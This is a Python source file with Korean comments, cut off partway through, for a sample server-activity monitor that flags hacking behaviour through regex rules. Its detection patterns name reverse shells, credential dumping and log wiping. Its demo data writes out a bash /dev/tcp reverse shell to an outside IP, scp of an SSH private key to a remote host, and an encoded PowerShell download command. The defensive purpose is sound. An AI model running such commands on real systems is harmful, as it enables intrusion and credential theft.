#!/usr/bin/env python3
"""
서버 실시간 행위 점검 프로그램 (샘플)
- Linux / Windows 공용
- 로그인 사용자, 실행 명령어, 셸 히스토리(검색), 파일 전송, 네트워크 연결을 수집
- 해킹 관련 패턴을 규칙 기반으로 탐지해 표에 위험도로 표시

실행 예:
  python server_monitor.py                # 1회 수집 후 표 출력 (실서버)
  python server_monitor.py --watch 5      # 5초마다 실시간 갱신
  python server_monitor.py --demo         # 해킹 탐지 데모 시나리오
  python server_monitor.py --demo --html report.html
  python server_monitor.py --html report.html

요구사항: Python 3.9+ (표준 라이브러리만으로 동작)
선택사항: pip install psutil  -> 타 사용자 프로세스/네트워크까지 상세 수집
권한: 타 사용자의 히스토리/프로세스를 보려면 Windows 관리자 / Linux root 권장
"""
from __future__ import annotations

import argparse
import csv
import html
import json
import os
import platform
import re
import socket
import subprocess
import sys
import time
import unicodedata
from collections import Counter
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from pathlib import Path

try:
    import psutil  # 선택사항
except ImportError:
    psutil = None  # type: ignore

# ---------------------------------------------------------------- 탐지 규칙
# (위험도, 카테고리, 정규식, 판정 사유)
RULES: list[tuple[str, str, str, str]] = [
    ("CRITICAL", "자격증명 탈취", r"mimikatz|sekurlsa|lsass.*dump|procdump.*lsass|comsvcs.*MiniDump|hashdump|credential.*dump|pass-the-hash|ptt\b",
     "비밀번호/해시 탈취 도구 - 계정 탈취 전조"),
    ("CRITICAL", "리버스 셸", r"bash\s+-i\s+.*(/dev/tcp|>&)|nc(\.exe)?\s+\S+\s+\d+\s+-e|netcat.*-e|powershell.*(-enc|-EncodedCommand)|FromBase64String|DownloadString|Meterpreter|msfvenom|reverse\s*shell|/dev/tcp/",
     "공격자 서버로 되돌아오는 셸 연결 의심"),
    ("CRITICAL", "민감 파일 조회", r"/etc/shadow|cat\s+/etc/passwd|SAM\\|SYSTEM\\|hives|ntds\.dit",
     "계정 DB(/etc/shadow, SAM, NTDS) 직접 조회"),
    ("CRITICAL", "공격/브루트포스 도구", r"sqlmap|hydra|medusa|hashcat|john\s+--wordlist|ncrack|cobalt|bloodhound",
     "취약점 스캔/암호 무차별 대입 도구 사용"),
    ("HIGH", "포트 스캔/정찰", r"\bnmap\b|\bmasscan\b|zenmap|port\s*scan|whoami\s*/all|net\s+localgroup\s+administrators|net\s+user\b",
     "네트워크/권한 구조 탐색(정찰)"),
    ("HIGH", "백업 삭제(랜섬웨어 전조)", r"vssadmin.*delete.*shadow|bcdedit.*recoveryenabled|wbadmin\s+delete|del\s+.*\.vhd\b",
     "섀도우 복사본 삭제 - 랜섬웨어 침입 전조"),
    ("HIGH", "지속성 등록", r"schtasks.*/create|reg\s+add.*\\Run|crontab|--user.*systemd|systemctl\s+enable\s+\S+\.service.*(tmp|dev)",
     "재부팅/예약 시 자동 실행되는 작업 등록"),
    ("HIGH", "계정 추가/권한 상승", r"net\s+user\s+\S+\s+\S+\s*/add|useradd|adduser|usermod\s+-aG\s+sudo|net\s+localgroup\s+administrators\s+\S+\s*/add",
     "새 관리자 계정 생성 시도"),
    ("HIGH", "원격 실행(횡적 이동)", r"psexec|wmic\s+/node:.*process\s+call\s+create|winrm|Invoke-Command\s+-ComputerName",
     "다른 서버로 원격 명령 실행"),
    ("HIGH", "다운로드 우회", r"bitsadmin\s+/transfer|certutil.*-urlcache|Invoke-Expression.*(Download|http)|IEX\s*\(.*http",
     "보안 검사 우회 다운로드(BITS/certutil)"),
    ("MEDIUM", "외부 파일 전송/다운로드", r"\bcurl\b|\bwget\b|Invoke-WebRequest|\biwr\b|\bscp\b|\bsftp\b|\brsync\b.*@|rclone|\bftp\s+\S|nc(\.exe)?\s+\S+\s+\d+",
     "외부 서버와 파일 전송 - 목적지 확인 필요"),
    ("MEDIUM", "압축(유출 준비 가능)", r"\bzip\b.*-P|\b7z\b|\btar\b.*[cz]f|Compress-Archive",
     "데이터 압축 - 외부 전송 전 준비일 수 있음"),
    ("MEDIUM", "권한 상승", r"sudo\s+(su|bash|sh|-i)|^su\s+root|chmod\s+777|RunAs.*Administrator|elevat",
     "root/관리자 권한 전환/권한 완화"),
    ("MEDIUM", "민감 설정 조회", r"cat\s+.*(\.env|id_rsa|credentials|\.pem|config\.php)|Get-Content.*\.env|type\s+.*\.env",
     "키/자격증명 파일 조회"),
    ("MEDIUM", "로그 삭제/조작", r"history\s+-c|rm\s+.*(/var/log|auth\.log|secure)|Clear-EventLog|wevtutil\s+cl|>\s*/var/log/",
     "흔적 삭제 시도"),
    ("LOW", "일반 점검", r".*",
     "특이 패턴 없음 - 정상 업무로 추정"),
]

FILE_TRANSFER_RE = re.compile(
    r"\bcurl\b|\bwget\b|Invoke-WebRequest|\biwr\b|\bscp\b|\bsftp\b|\brsync\b|\brclone\b|\bftp\b|bitsadmin|certutil.*-urlcache|nc(\.exe)?\s+\S+\s+\d+", re.I)


def classify(text: str) -> tuple[str, str, str]:
    """(위험도, 카테고리, 사유) 반환"""
    for level, category, pattern, reason in RULES:
        if re.search(pattern, text, re.I | re.M):
            return level, category, reason
    return "LOW", "일반", "특이 패턴 없음"


def is_file_transfer(text: str) -> bool:
    return bool(FILE_TRANSFER_RE.search(text))


# ---------------------------------------------------------------- 데이터 모델
@dataclass
class Session:
    user: str
    host: str = ""
    terminal: str = ""
    started: str = ""
    source: str = "로컬/콘솔"
    processes: list[str] = field(default_factory=list)


@dataclass
class Activity:
    time: str
    user: str
    kind: str          # 명령어 / 검색/히스토리 / 파일전송 / 프로세스 / 네트워크 / 로그인
    content: str
    level: str         # CRITICAL / HIGH / MEDIUM / LOW
    category: str
    reason: str
    is_new: bool = False  # watch 모드에서 직전 갱신 이후 새로 발견된 항목

    @property
    def verdict(self) -> str:
        return {"CRITICAL": "[!!] 해킹 의심", "HIGH": "[!] 주의",
                "MEDIUM": "[*] 확인필요", "LOW": "[OK] 정상"}.get(self.level, "[OK] 정상")


SENSITIVE_RE = re.compile(r"id_rsa|id_ed25519|\.env\b|credentials|\.pem\b|/etc/shadow|/etc/passwd|ntds\.dit|\.kdbx", re.I)


def make_activity(ts, user, kind, content) -> Activity:
    level, category, reason = classify(content)
    if is_file_transfer(content) and SENSITIVE_RE.search(content):
        level, category, reason = "HIGH", "민감 파일 외부 전송", "개인키·자격증명 파일을 외부로 전송 — 데이터 유출 의심"
    elif is_file_transfer(content) and level == "LOW":
        level, category = "MEDIUM", "외부 파일 전송/다운로드"
    return Activity(ts, user, kind, content.strip()[:110], level, category, reason)


# ---------------------------------------------------------------- 수집: 사용자
def run_capture(args: list[str], timeout: int = 8) -> str:
    try:
        r = subprocess.run(args, capture_output=True, text=True, timeout=timeout, errors="replace")
        return r.stdout or ""
    except Exception:
        return ""


def collect_users() -> list[Session]:
    sysname = platform.system()
    me = os.environ.get("USERNAME") or os.environ.get("USER") or "unknown"
    sessions: dict[str, Session] = {}

    if psutil is not None:
        try:
            for u in psutil.users():
                s = sessions.setdefault(u.name, Session(user=u.name))
                s.terminal = u.terminal or s.terminal
                s.host = u.host or s.host
                if u.started:
                    s.started = datetime.fromtimestamp(u.started).strftime("%m-%d %H:%M")
                if u.host:
                    s.source = u.host
        except Exception:
            pass

    if not sessions:
        if sysname == "Windows":
            out = run_capture(["quser"])
            for line in out.splitlines()[1:]:
                parts = line.split()
                if parts:
                    sessions[parts[0].lstrip(">")] = Session(user=parts[0].lstrip(">"),
                                                             terminal=parts[1] if len(parts) > 1 else "")
        elif sysname == "Linux":
            out = run_capture(["who"])
            for line in out.splitlines():
                p = line.split()
                if p:
                    sessions[p[0]] = Session(user=p[0], terminal=p[1] if len(p) > 1 else "",
                                             started=f"{p[2]} {p[3]}" if len(p) > 3 else "",
                                             source=p[4].strip("()") if len(p) > 4 else "로컬")
    if me not in sessions:
        sessions[me] = Session(user=me, terminal="console(현재 세션)")
    return list(sessions.values())


# ---------------------------------------------------------------- 수집: 프로세스/네트워크
def collect_processes() -> list[tuple[str, str, str]]:
    """(사용자, 이름, 명령줄) 목록"""
    out: list[tuple[str, str, str]] = []
    if psutil is not None:
        for p in psutil.process_iter(["pid", "username", "name", "cmdline"]):
            try:
                info = p.info
                cmd = " ".join(info.get("cmdline") or []).strip() or info.get("name") or ""
                uname = (info.get("username") or "?").split("\\")[-1]  # HOST\user -> user
                out.append((uname, info.get("name") or "?", cmd))
            except Exception:
                continue
        return out
    if platform.system() == "Windows":
        ps = ("Get-CimInstance Win32_Process | Select-Object Name,ProcessId,CommandLine "
              "| ConvertTo-Csv -NoTypeInformation")
        raw = run_capture(["powershell", "-NoProfile", "-Command", ps])
        for row in csv.DictReader(raw.splitlines()):
            out.append((os.environ.get("USERNAME", "?"), row.get("Name", "?"), row.get("CommandLine") or ""))
    else:
        raw = run_capture(["ps", "-eo", "user,comm,args", "--no-headers"])
        for line in raw.splitlines():
            p = line.split(None, 2)
            if len(p) == 3:
                out.append((p[0], p[1], p[2]))
    return out


def collect_network() -> list[tuple[str, str, str]]:
    """(사용자, 프로세스, 원격주소) ESTABLISHED 연결"""
    out: list[tuple[str, str, str]] = []
    if psutil is not None:
        proc_cache: dict[int, tuple[str, str]] = {}
        for c in psutil.net_connections(kind="inet"):
            if c.status != "ESTABLISHED" or not c.raddr:
                continue
            pid = c.pid or 0
            if pid not in proc_cache:
                try:
                    pr = psutil.Process(pid)
                    proc_cache[pid] = ((pr.username() or "?").split("\\")[-1], pr.name() or "?")
                except Exception:
                    proc_cache[pid] = ("?", "?")
            user, name = proc_cache[pid]
            out.append((user, name, f"{c.raddr.ip}:{c.raddr.port}"))
        return out[:30]
    raw = run_capture(["netstat", "-ano"] if platform.system() == "Windows" else ["ss", "-tnp"])
    for line in raw.splitlines():
        if "ESTABLISHED" in line:
            parts = line.split()
            if len(parts) >= 5:
                out.append(("?", parts[-1], parts[4] if platform.system() == "Windows" else parts[4]))
    return out[:30]


# ---------------------------------------------------------------- 수집: 히스토리
# 히스토리 줄 자체에는 실행시각이 없는 경우가 많다(PSReadLine, bash 기본값).
# 그래서 실제 실행시각은 별도 기록에서 대조한다:
#  - PowerShell: Operational 로그 4104(스크립트 블록 로그)의 이벤트 시각
#  - bash: HISTTIMEFORMAT으로 남는 "#<epoch>" 주석 줄
#  - zsh: 확장 히스토리 ": <epoch>:<경과>;<명령>"
# 대조할 기록이 없으면 실제 시각은 None(표에서는 "시각없음")으로 두고,
# 수집/불러온 시각으로 절대 대체하지 않는다.
UNKNOWN_TIME = "시각없음"


def _fmt_dt(dt: datetime | None) -> str | None:
    return dt.strftime("%m-%d %H:%M:%S") if dt else None


def _norm_cmd(s: str) -> str:
    return " ".join(str(s).split()).strip()


_PS_EVENT_CACHE: tuple[float, dict[str, list[datetime]]] = (0.0, {})


def _ps_scriptblock_times() -> dict[str, list[datetime]]:
    """PowerShell Operational 4104 이벤트에서 명령 -> 실제 실행시각 목록 (10초 캐시)"""
    global _PS_EVENT_CACHE
    ts, cached = _PS_EVENT_CACHE
    if cached and time.monotonic() - ts < 10:
        return cached
    script = (
        "$ev = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} "
        "-MaxEvents 1000 -ErrorAction SilentlyContinue\n"
        "foreach ($e in $ev) {\n"
        "  $t = $e.TimeCreated.ToString('yyyy-MM-ddTHH:mm:ss')\n"
        "  if ($e.Properties[1].Value -ne 1) { continue }\n"  # MessageTotal==1 (단일 조각)만
        "  $txt = ($e.Properties[2].Value -replace \"`r`n\", ' ' -replace \"`n\", ' ' -replace \"`t\", ' ').Trim()\n"
        "  if ($txt) { \"$t`t$txt\" }\n"
        "}\n"
    )
    raw = run_capture(["powershell", "-NoProfile", "-Command", script], timeout=25)
    result: dict[str, list[datetime]] = {}
    for line in raw.splitlines():
        parts = line.split("\t", 1)
        if len(parts) != 2:
            continue
        try:
            dt = datetime.strptime(parts[0].strip(), "%Y-%m-%dT%H:%M:%S")
        except ValueError:
            continue
        key = _norm_cmd(parts[1])
        if key:
            result.setdefault(key, []).append(dt)
    for v in result.values():
        v.sort()
    _PS_EVENT_CACHE = (time.monotonic(), result)
    return result


def _parse_shell_history(path: Path) -> list[tuple[str, datetime | None]]:
    """bash(#epoch 주석) / zsh(: epoch;cmd 확장형) 히스토리 파싱 -> (명령, 실제시각|None)"""
    entries: list[tuple[str, datetime | None]] = []
    pending: datetime | None = None

    def to_dt(epoch: int) -> datetime | None:
        try:
            return datetime.fromtimestamp(epoch)
        except (OverflowError, OSError, ValueError):
            return None

    for raw in path.read_text(encoding="utf-8", errors="ignore").splitlines():
        line = raw.rstrip()
        if re.fullmatch(r"#\d{9,}", line.strip()):
            pending = to_dt(int(line.strip()[1:]))
            continue
        m = re.match(r": (\d{9,}):\d+;(.*)$", line)
        if m:
            entries.append((m.group(2), to_dt(int(m.group(1)))))
            pending = None
            continue
        if line.strip():
            entries.append((line, pending))
            pending = None
    return entries


def collect_history(limit: int = 25) -> list[tuple[str, str, str, str | None]]:
    """(사용자, 종류, 명령어, 실제실행시각|None) - 시각이 확인 안 되면 None"""
    results: list[tuple[str, str, str, str | None]] = []
    home = Path.home()
    is_win = platform.system() == "Windows"
    if is_win:
        candidates: list[tuple[str, Path]] = [
            ("PowerShell 히스토리", Path(os.environ.get("APPDATA", ""))
             / "Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt")]
    else:
        candidates = [("bash 히스토리", home / ".bash_history"),
                      ("zsh 히스토리", home / ".zsh_history"),
                      ("Python 히스토리", home / ".python_history")]
        for h in sorted(Path("/home").glob("*/.bash_history")) if Path("/home").exists() else []:
            candidates.append((f"{h.parent.name} bash", h))

    me = os.environ.get("USERNAME") or os.environ.get("USER") or "unknown"

    # PowerShell은 실제시각을 이벤트 로그에서 대조한다 (명령별 큐: 같은 명령 반복 시 순서대로)
    ps_queues: dict[str, list[datetime]] = {}
    if is_win:
        try:
            ps_queues = {k: list(v) for k, v in _ps_scriptblock_times().items()}
        except Exception:
            ps_queues = {}

    for label, path in candidates:
        try:
            if not path.is_file():
                continue
            if is_win or label == "Python 히스토리":
                entries: list[tuple[str, datetime | None]] = []
                for ln in path.read_text(encoding="utf-8", errors="ignore").splitlines():
                    if not ln.strip():
                        continue
                    actual = None
                    if is_win and ps_queues.get(_norm_cmd(ln)):
                        actual = ps_queues[_norm_cmd(ln)].pop(0)
                    entries.append((ln.rstrip(), actual))
            else:
                entries = _parse_shell_history(path)
            for cmd, actual in entries[-limit:]:
                results.append((me, label, cmd, _fmt_dt(actual)))
        except Exception:
            continue
    return results


# ---------------------------------------------------------------- 수집: cmd 콘솔 화면
# cmd.exe의 대화형 내장 명령(dir, cd, type 등)은 히스토리 파일도, 별도 프로세스도 남기지 않으므로
# PSReadLine/프로세스 폴링으로는 잡히지 않는다. 대신 cmd가 속한 콘솔 버퍼를 읽어
# 프롬프트 줄(">명령")을 추출하고, 명령 줄이 스크롤되어 사라진 경우에는 dir 출력 패턴으로 추정한다.
def _scrape_console_main(pid: int) -> int:
    """(헬퍼 프로세스 전용) PID의 콘솔 화면 줄 목록을 JSON으로 stdout에 출력"""
    import ctypes
    from ctypes import wintypes

    class COORD(ctypes.Structure):
        _fields_ = [("X", ctypes.c_short), ("Y", ctypes.c_short)]

    class SMALL_RECT(ctypes.Structure):
        _fields_ = [("Left", ctypes.c_short), ("Top", ctypes.c_short),
                    ("Right", ctypes.c_short), ("Bottom", ctypes.c_short)]

    class CSBI(ctypes.Structure):
        _fields_ = [("dwSize", COORD), ("dwCursorPosition", COORD), ("wAttributes", wintypes.WORD),
                    ("srWindow", SMALL_RECT), ("dwMaximumWindowSize", COORD)]

    k = ctypes.windll.kernel32
    lines: list[str] = []
    try:
        k.FreeConsole()
        if not k.AttachConsole(pid):
            raise OSError("AttachConsole 실패")
        h = k.CreateFileW("CONOUT$", 0x80000000, 0x3, None, 3, 0, None)  # GENERIC_READ, SHARE R/W, OPEN_EXISTING
        if h == -1:
            raise OSError("CONOUT$ 열기 실패")
        info = CSBI()
        if not k.GetConsoleScreenBufferInfo(h, ctypes.byref(info)):
            raise OSError("GetConsoleScreenBufferInfo 실패")
        width = info.dwSize.X
        end_y = info.dwCursorPosition.Y
        start_y = max(0, end_y - 299)  # 최근 300줄만 (클래식 conhost 스크롤백 포함)
        for y in range(start_y, end_y + 1):
            buf = ctypes.create_unicode_buffer(width + 1)
            read = wintypes.DWORD(0)
            if k.ReadConsoleOutputCharacterW(h, buf, width, COORD(0, y), ctypes.byref(read)):
                lines.append(buf.value.rstrip())
    except Exception:
        lines = []
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    print(json.dumps(lines, ensure_ascii=False))
    return 0


CMD_PROMPT_RE = re.compile(r"^(?:[A-Za-z]:\\.*|\\\\\S+)>\s*(\S.*)$")
DIR_OUT_RE = re.compile(r"디렉터리|Directory of", re.I)
DIR_SUMMARY_RE = re.compile(r"\d+개 파일|\d+개 디렉터리|\d+\s+File\(s\)|\d+\s+Dir\(s\)")


def _interactive_cmd_pids() -> list[tuple[int, str]]:
    """대화형 cmd.exe 목록 (pid, 사용자) - cmd /c 일회성 실행은 제외"""
    out: list[tuple[int, str]] = []
    if psutil is not None:
        for p in psutil.process_iter(["pid", "name", "username", "cmdline"]):
            try:
                if (p.info.get("name") or "").lower() != "cmd.exe":
                    continue
                cmdline = " ".join(p.info.get("cmdline") or [])
                if re.search(r"\bcmd(\.exe)?\s+/[ck]\b", cmdline, re.I):
                    continue
                out.append((p.info["pid"], (p.info.get("username") or "?").split("\\")[-1]))
            except Exception:
                continue
    else:
        raw = run_capture(["tasklist", "/FI", "IMAGENAME eq cmd.exe", "/FO", "CSV", "/NH"])
        for row in csv.reader(raw.splitlines()):
            if len(row) >= 2 and row[1].isdigit():
                out.append((int(row[1]), "?"))
    return out[:3]


def collect_console_cmds() -> list[tuple[str, str]]:
    """(사용자, 명령어) - cmd 콘솔 화면에서 읽은 프롬프트 명령 + 스크롤된 dir 추정"""
    results: list[tuple[str, str]] = []
    if platform.system() != "Windows":
        return results
    for pid, user in _interactive_cmd_pids():
        try:
            r = subprocess.run([sys.executable, os.path.abspath(__file__), "--scrape-console", str(pid)],
                               capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=6)
            lines = json.loads(r.stdout.strip().splitlines()[-1]) if r.stdout.strip() else []
        except Exception:
            continue
        cmds: list[str] = []
        for ln in lines:
            m = CMD_PROMPT_RE.match(ln.strip())
            if m and m.group(1).strip() and m.group(1).strip() not in cmds:
                cmds.append(m.group(1).strip())
        for c in cmds:
            results.append((user, c))
        # 프롬프트 줄이 위로 스크롤되어 사라진 경우: dir 출력 헤더/요약으로 실행 추정
        joined = "\n".join(lines[-60:])
        if DIR_OUT_RE.search(joined) and DIR_SUMMARY_RE.search(joined) \
                and not any(re.search(r"\bdir\b", c, re.I) for c in cmds):
            results.append((user, "dir (콘솔 화면 출력에서 실행 추정)"))
    return results


# ---------------------------------------------------------------- 표 렌더링
def disp_width(s: str) -> int:
    w = 0
    for ch in s:
        w += 2 if unicodedata.east_asian_width(ch) in ("W", "F") else 1
    return w


def pad(s: str, width: int) -> str:
    return s + " " * max(0, width - disp_width(s))


def print_table(headers: list[str], rows: list[list[str]], color: bool = True) -> None:
    widths = [disp_width(h) for h in headers]
    for r in rows:
        for i, c in enumerate(r):
            widths[i] = max(widths[i], disp_width(str(c)))
    sep = "+" + "+".join("-" * (w + 2) for w in widths) + "+"
    print(sep)
    print("|" + "|".join(" " + pad(h, widths[i]) + " " for i, h in enumerate(headers)) + "|")
    print(sep)
    for r in rows:
        line = "|" + "|".join(" " + pad(str(c), widths[i]) + " " for i, c in enumerate(r)) + "|"
        if color:
            joined = " ".join(r)
            if "해킹 의심" in joined:
                line = "\033[91m" + line + "\033[0m"
            elif "주의" in joined or "확인필요" in joined:
                line = "\033[93m" + line + "\033[0m"
        print(line)
    print(sep)


LEVEL_ORDER = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}


def build_real() -> tuple[list[Session], list[Activity]]:
    now = datetime.now().strftime("%m-%d %H:%M:%S")  # 프로세스/네트워크는 관찰 시각이 곧 기록 시각
    users = collect_users()
    procs = collect_processes()
    by_user: dict[str, list[str]] = {}
    for user, name, cmd in procs:
        by_user.setdefault(user, []).append(name)
    for s in users:
        seen = list(dict.fromkeys(by_user.get(s.user, [])))
        s.processes = seen[:6]

    activities: list[Activity] = []
    for user, label, cmd, actual_time in collect_history():
        kind = "파일전송" if is_file_transfer(cmd) else "검색/히스토리"
        # 실제 실행시각을 확인한 경우만 그 시각을, 아니면 수집 시각으로 속이지 않고 UNKNOWN_TIME
        activities.append(make_activity(actual_time or UNKNOWN_TIME, user, kind, cmd))
    # cmd.exe 대화형 명령 (히스토리 파일이 없어 콘솔 화면에서 수집)
    seen_console: set[tuple[str, str]] = {(a.user, a.content) for a in activities}
    for user, cmd in collect_console_cmds():
        if (user, cmd) not in seen_console:
            kind = "파일전송" if is_file_transfer(cmd) else "콘솔(cmd)"
            activities.append(make_activity(UNKNOWN_TIME, user, kind, cmd))
            seen_console.add((user, cmd))
    for user, name, cmd in procs:
        level, _, _ = classify(cmd)
        if level in ("CRITICAL", "HIGH") or cmd != name:  # 의심 프로세스/인자 있는 것만 표에
            if level in ("CRITICAL", "HIGH"):
                activities.append(make_activity(now, user, "프로세스", f"{name} {cmd}"))
    for user, name, remote in collect_network():
        activities.append(make_activity(now, user, "네트워크", f"{name} -> {remote} 연결 중"))
    activities.sort(key=lambda a: (LEVEL_ORDER.get(a.level, 9), a.time == UNKNOWN_TIME, a.time))
    return users, activities


# ---------------------------------------------------------------- 데모 데이터
def build_demo() -> tuple[list[Session], list[Activity]]:
    t = datetime.now() - timedelta(minutes=20)
    def tm(m): return (t + timedelta(minutes=m)).strftime("%H:%M:%S")

    users = [
        Session("admin", "SRV-WEB-01 (Ubuntu 22.04)", "pts/0", "12-13 21:58", "10.10.1.5 (사무실)", ["sshd", "bash", "systemctl"]),
        Session("kim.dev", "SRV-WEB-01 (Ubuntu 22.04)", "pts/1", "12-13 22:01", "10.10.1.22 (사무실)", ["bash", "nmap", "curl", "scp"]),
        Session("park.jun", "SRV-WEB-01 (Ubuntu 22.04)", "pts/2", "12-13 22:07", "10.10.1.31 (VPN)", ["bash", "vim"]),
        Session("jseo", "SERVER-DC01 (Windows Server 2022)", "콘솔", "12-13 22:03", "10.10.2.9 (사무실)", ["powershell.exe", "explorer.exe"]),
        Session("(알수없음)", "SRV-WEB-01 (Ubuntu 22.04)", "pts/3", "12-13 22:12", "185.220.x.x (외부)", ["sshd"]),
    ]
    raw = [
        (0, "admin", "명령어", "systemctl status nginx && journalctl -u nginx --since today"),
        (2, "kim.dev", "검색/히스토리", "grep -r \"password\" /var/log/auth.log | tail -20"),
        (4, "kim.dev", "파일전송", "curl -O https://files.example.com/deploy/app.tar.gz"),
        (6, "(알수없음)", "로그인", "SSH 로그인 실패 47회 (185.220.x.x, root 계정 대상)"),
        (8, "kim.dev", "명령어", "nmap -sS -p 1-1000 10.10.2.0/24"),
        (10, "kim.dev", "파일전송", "scp ~/.ssh/id_rsa backup@203.0.113.80:/tmp/"),
        (11, "kim.dev", "명령어", "bash -i >& /dev/tcp/185.220.14.9/4444 0>&1"),
        (13, "kim.dev", "검색/히스토리", "cat /etc/shadow | head"),
        (14, "kim.dev", "파일전송", "zip -P1234 backup.zip /home/kim.dev/project/"),
        (15, "park.jun", "명령어", "sudo su -"),
        (16, "park.jun", "명령어", "crontab -e  # 매일 03:00 /tmp/backup.sh 실행 등록"),
        (17, "jseo", "명령어", "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"),
        (18, "jseo", "파일전송", "Invoke-WebRequest https://cdn.example.com/agent.msi -OutFile C:\\Temp\\agent.msi"),
        (19, "admin", "명령어", "apt update && apt upgrade -y libssl3"),
    ]
    activities = [make_activity(tm(m), u, k, c) for m, u, k, c in raw]
    # 로그인 실패는 규칙 외 보조 판정
    for a in activities:
        if "SSH 로그인 실패" in a.content:
            a.level, a.category, a.reason = "HIGH", "무차별 대입(브루트포스)", "짧은 시간 다수 실패 로그인 - 비밀번호 대입 공격 의심"
    activities.sort(key=lambda a: (LEVEL_ORDER.get(a.level, 9), a.time))
    return users, activities


# ---------------------------------------------------------------- 출력
def _activity_key(a: Activity) -> tuple[str, str, str]:
    return (a.user, a.kind, a.content)


def mark_new_activities(activities: list[Activity], prev: Counter) -> tuple[Counter, int]:
    """직전 갱신 대비 새로 늘어난 항목에 is_new 표시. 중복 명령은 개수(Counter)로 비교한다.
    반환: (현재 기준 Counter, 신규 건수)"""
    current: Counter = Counter(_activity_key(a) for a in activities)
    surplus = current - prev
    new_count = 0
    for a in activities:
        k = _activity_key(a)
        if surplus.get(k, 0) > 0:
            a.is_new = True
            surplus[k] -= 1
            new_count += 1
        else:
            a.is_new = False
    return current, new_count


def render(users: list[Session], activities: list[Activity], demo: bool, color: bool,
           refresh: int = 0, new_count: int = 0) -> None:
    os_name = platform.system()
    print("=" * 100)
    print(f" 서버 실시간 행위 점검  |  호스트: {socket.gethostname()}  |  OS: {os_name} {platform.release()}"
          f"  |  점검시각: {datetime.now():%Y-%m-%d %H:%M:%S}  |  모드: {'데모(가상 시나리오)' if demo else '실서버 수집'}")
    bad = sum(1 for a in activities if a.level in ("CRITICAL", "HIGH"))
    print(f" 접속 사용자 {len(users)}명  |  수집 활동 {len(activities)}건  |  해킹 의심/주의 {bad}건"
          f"  |  수집원: psutil={'사용' if psutil else '없음(표준수집)'}"
          + (f"  |  갱신 #{refresh} 신규 {new_count}건" if refresh > 1 else
             "  |  갱신 #1 (기준 기록)" if refresh == 1 else ""))
    print("=" * 100)

    print("\n[1] 현재 접속 사용자 현황")
    print_table(["사용자", "서버/OS", "터미널", "로그인", "출처", "현재 실행 중(주요 프로세스)"],
                [[s.user, s.host or socket.gethostname(), s.terminal or "-", s.started or "-",
                  s.source, ", ".join(s.processes) or "-"] for s in users], color=color)

    print("\n[2] 실시간 활동 (명령어 / 검색/히스토리 / 파일 전송 / 네트워크) - 위험도 순 정렬")
    print_table(["시간", "사용자", "유형", "내용", "위험도", "판정"],
                [[a.time, a.user, a.kind, a.content, a.level,
                  a.verdict + (" (신규)" if a.is_new else "")] for a in activities], color=color)

    vuln = [a for a in activities if a.level != "LOW"]
    print(f"\n[3] 해킹 관련 의심 행위 상세 ({len(vuln)}건) - 빨강=해킹 의심, 노랑=주의/확인필요)")
    if vuln:
        print_table(["시간", "사용자", "분류", "위험도", "사유"],
                    [[a.time, a.user, a.category, a.level, a.reason] for a in vuln], color=color)
    else:
        print("  의심 행위 없음")
    print("\n※ 실제 서버에서는 관리자/root 권한으로 실행해야 타 사용자 히스토리/프로세스까지 수집됩니다.")
    print("※ 히스토리는 실제 실행시각이 기록/로그에서 확인될 때만 그 시각을 표시하고, 확인할 수 없는 과거 기록은 '시각없음'으로 표시합니다(불러온 시각으로 대체하지 않음). watch 모드에서는 이전 갱신 이후 새로 발견된 행에만 (신규)라고 표시합니다.")


def write_html(users: list[Session], activities: list[Activity], demo: bool, path: Path) -> None:
    badge = {"CRITICAL": "#dc3545", "HIGH": "#fd7e14", "MEDIUM": "#ffc107", "LOW": "#198754"}
    def esc(s): return html.escape(str(s))
    user_rows = "".join(
        f"<tr><td>{esc(s.user)}</td><td>{esc(s.host)}</td><td>{esc(s.terminal)}</td>"
        f"<td>{esc(s.started)}</td><td>{esc(s.source)}</td><td>{esc(', '.join(s.processes))}</td></tr>" for s in users)
    act_rows = "".join(
        f'<tr><td>{esc(a.time)}</td><td>{esc(a.user)}</td><td>{esc(a.kind)}</td><td>{esc(a.content)}</td>'
        f'<td><span style="background:{badge[a.level]};color:#fff;padding:2px 8px;border-radius:10px">{a.level}</span></td>'
        f'<td>{esc(a.verdict)}</td><td>{esc(a.category)} - {esc(a.reason)}</td></tr>' for a in activities)
    body = f"""<!DOCTYPE html><html lang="ko"><head><meta charset="utf-8">
<title>서버 행위 점검 리포트</title>
<style>body{{font-family:'Malgun Gothic',sans-serif;margin:24px}}table{{border-collapse:collapse;width:100%;margin-bottom:28px}}
th,td{{border:1px solid #ccc;padding:7px;font-size:13px;text-align:left}}th{{background:#24344e;color:#fff}}
h1{{font-size:20px}}h2{{font-size:16px;color:#24344e}}</style></head><body>
<h1>서버 실시간 행위 점검 리포트 - {esc(socket.gethostname())} ({esc(platform.system())})</h1>
<p>점검시각: {datetime.now():%Y-%m-%d %H:%M:%S} / 모드: {'데모' if demo else '실서버 수집'} /
접속 {len(users)}명 / 활동 {len(activities)}건 / 의심 {sum(1 for a in activities if a.level in ('CRITICAL','HIGH'))}건</p>
<h2>[1] 접속 사용자 현황</h2><table><tr><th>사용자</th><th>서버/OS</th><th>터미널</th><th>로그인</th><th>출처</th><th>실행 중 프로세스</th></tr>{user_rows}</table>
<h2>[2] 실시간 활동 및 해킹 판정</h2><table><tr><th>시간</th><th>사용자</th><th>유형</th><th>내용</th><th>위험도</th><th>판정</th><th>분류/사유</th></tr>{act_rows}</table>
</body></html>"""
    path.write_text(body, encoding="utf-8")
    print(f"HTML 리포트 저장: {path}")


def clear() -> None:
    os.system("cls" if platform.system() == "Windows" else "clear")


def main() -> int:
    if "--scrape-console" in sys.argv:  # 콘솔 수집 헬퍼 (부모 프로세스가 내부 호출)
        i = sys.argv.index("--scrape-console")
        return _scrape_console_main(int(sys.argv[i + 1]))
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace", line_buffering=True)
    except Exception:
        pass
    ap = argparse.ArgumentParser(description="서버 로그인 사용자 행위 실시간 점검 (샘플)")
